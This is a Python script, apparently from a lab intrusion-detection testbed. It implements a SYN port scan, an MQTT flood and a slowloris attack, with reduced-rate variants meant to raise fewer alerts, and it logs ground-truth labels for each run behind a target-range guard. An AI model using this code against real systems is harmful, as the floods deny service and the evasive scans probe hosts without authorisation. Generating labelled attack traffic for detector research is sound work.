#!/usr/bin/env python3
"""Catálogo v0 de ataques (tarea C2-C4). Todos pasan por la guarda de run.py.

| ataque       | ficha                                                            |
|--------------|------------------------------------------------------------------|
| escaneo      | SYN scan de puertos 1-500 del objetivo, ~150 paquetes/s          |
| mqtt_flood   | 40 conexiones MQTT, 200 publicaciones/s agregadas                |
| slowloris    | 45 sockets HTTP parcialmente abiertos contra :8080               |

Variantes (C4): 'reducida' escala la tasa a ~30 % con jitter para generar menos
alertas; 'lenta' alarga el escaneo (menos paquetes por ventana de detección).
"""
import argparse
import os
import json
import random
import socket
import ssl
import sys
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

import paho.mqtt.client as mqtt
from scapy.all import conf, send, TCP, IP

sys.path.insert(0, os.path.join(ROOT, "attacks"))
from run import validar_objetivo, validar_tasa, fila_ground_truth, guardar_gt

GT_RUTA = os.path.join(ROOT, "runs/lab/ground_truth.jsonl")


def escaneo(objetivo: str, duracion: float, factor: float):
    """SYN scan con scapy: puertos 1-500 a ~150 pps (reducida: ~45 pps)."""
    puertos = list(range(1, 501))
    random.shuffle(puertos)
    rate = validar_tasa(int(150 * factor))
    n = 0
    t0 = time.monotonic()
    while time.monotonic() - t0 < duracion and n < len(puertos):
        p = puertos[n % len(puertos)]
        send(IP(dst=objetivo) / TCP(dport=p, flags="S", sport=random.randint(40000, 60000)),
             verbose=0)
        n += 1
        time.sleep(1.0 / rate + random.random() * 0.002 * factor)
    return {"paquetes": n, "tasa_cfg": rate}


def mqtt_flood(objetivo: str, duracion: float, factor: float):
    """Inundación MQTT: conexiones masivas + publicaciones, con QoS 0."""
    qps_por_conexion = validar_tasa(int(5 * factor))
    n_conn = max(5, int(40 * factor))
    clientes = []
    for i in range(n_conn):
        try:
            c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                            client_id=f"flood-{i}-{random.randint(0, 9999)}",
                            protocol=mqtt.MQTTv311)
            c.connect(objetivo, 1883, keepalive=10)
            c.loop_start()
            clientes.append(c)
        except Exception:
            pass
    enviados, t0 = 0, time.monotonic()
    intervalo = 1.0 / qps_por_conexion
    while time.monotonic() - t0 < duracion:
        for c in clientes:
            try:
                c.publish("flood/telemetria", json.dumps({"ts": time.time(), "seq": enviados}), qos=0)
                enviados += 1
            except Exception:
                pass
        enviados += 1  # marco del bucle
        time.sleep(intervalo)
    for c in clientes:
        try:
            c.disconnect()
        except Exception:
            pass
    return {"conexiones": len(clientes), "publicaciones": enviados}


def slowloris(objetivo: str, duracion: float, factor: float):
    """Slowloris: sockets parcialmente abiertos que mantienen al servidor ocupado."""
    n = max(5, int(45 * factor))
    socks = []
    t0 = time.monotonic()
    while len(socks) < n and time.monotonic() - t0 < duracion:
        try:
            s = socket.create_connection((objetivo, 8080), timeout=3)
            s.send(b"GET /download.bin HTTP/1.1\r\nHost: x\r\n")
            socks.append(s)
        except Exception:
            break
        time.sleep(0.02 * (1.0 / max(factor, 0.05)))
    # mantener los sockets vivos (envío de cabeceras parciales)
    while time.monotonic() - t0 < duracion:
        for s in list(socks):
            try:
                s.send(b"X-a: 1\r\n")
            except Exception:
                socks.remove(s)
        time.sleep(1.0)
    for s in socks:
        try:
            s.close()
        except Exception:
            pass
    return {"sockets": len(socks)}


ATACKS = {"escaneo": escaneo, "mqtt_flood": mqtt_flood, "slowloris": slowloris}
FACTORES = {"default": 1.0, "reducida": 0.3, "lenta": 0.3}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--tipo", required=True, choices=ATACKS)
    ap.add_argument("--objetivo", required=True)
    ap.add_argument("--duracion", type=float, default=60)
    ap.add_argument("--variante", default="default", choices=FACTORES)
    ap.add_argument("--gt", default=GT_RUTA, help="ruta del ground truth")
    args = ap.parse_args()

    objetivo = validar_objetivo(args.objetivo)  # guarda: aborta fuera de rango
    factor = FACTORES[args.variante]
    t0 = time.time()
    detalle = ATACKS[args.tipo](objetivo, args.duracion, factor)
    t1 = time.time()
    gt = fila_ground_truth(args.tipo, args.variante, objetivo, t0, t1, detalle)
    guardar_gt(gt, args.gt)
    print(json.dumps(gt), flush=True)


if __name__ == "__main__":
    main()
